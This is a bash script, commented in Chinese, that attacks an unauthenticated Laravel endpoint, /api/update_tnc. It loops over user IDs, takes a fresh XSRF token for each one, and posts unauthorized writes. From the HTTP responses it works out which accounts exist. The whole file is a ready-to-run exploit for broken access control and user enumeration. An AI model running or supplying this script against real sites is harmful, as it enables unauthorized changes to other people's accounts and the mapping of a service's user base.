#!/usr/bin/env bash
# Laravel 代理系统 /api/update_tnc 未鉴权越权写 + user_id 存在性 oracle
# 用法: bash update_tnc_unauth_idor.sh <base_url> [起始id] [结束id]
# 前置: 无需任何账号；每个 id 用全新会话（XSRF-TOKEN 轮换）
# 判据: 200 + {"status_code":"200"} => EXISTS（且写路径已执行）
#       500 Server Error / "账号不存在，请重试" => NOT_EXIST
set -u
BASE="${1:-https://dl.example.com}"; BASE="${BASE%/}"
START="${2:-1}"; END="${3:-50}"
UA="Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Mobile Safari/537.36"
SLEEP=1

get_token() {
  # 返回 "<cookiejar> <xsrf>"，调用方用完自行删除 cookie jar
  local cj; cj=$(mktemp)
  curl -sk -c "$cj" -A "$UA" "$BASE/" -o /dev/null
  local xsrf
  xsrf=$(python3 - "$cj" <<'PY'
import sys, urllib.parse
cj = sys.argv[1]
val = ''
for line in open(cj):
    parts = line.split('\t')
    if len(parts) >= 7 and parts[5].upper() == 'XSRF-TOKEN':
        val = urllib.parse.unquote(parts[6].strip())
        break
print(val)
PY
)
  echo "$cj|$xsrf"
}

probe() {
  local uid="$1"
  local pair; pair=$(get_token)
  local cj="${pair%%|*}"; local xsrf="${pair#*|}"
  local body code resp
  body=$(curl -sk -b "$cj" -A "$UA" \
        -H "X-XSRF-TOKEN: $xsrf" \
        -H 'X-Requested-With: XMLHttpRequest' \
        -H 'Content-Type: application/x-www-form-urlencoded' \
        -d "user_id=${uid}" \
        -w '\n__HTTP__%{http_code}' \
        "$BASE/api/update_tnc")
  rm -f "$cj"
  code="${body##*__HTTP__}"; body="${body%__HTTP__*}"
  if [ "$code" = "200" ] && echo "$body" | grep -q '"status_code":"200"'; then
    echo "user_id=${uid}  EXISTS   (${code})  ${body//$'\n'/ }"
  elif [ "$code" = "419" ]; then
    echo "user_id=${uid}  CSRF_FAIL(${code})  ${body//$'\n'/ }"
  else
    echo "user_id=${uid}  NOT_EXIST(${code})  ${body//$'\n'/ }"
  fi
}

echo "[i] target=$BASE ids=$START..$END (each id = fresh session)"
for uid in $(seq "$START" "$END"); do
  probe "$uid"
  sleep "$SLEEP"
done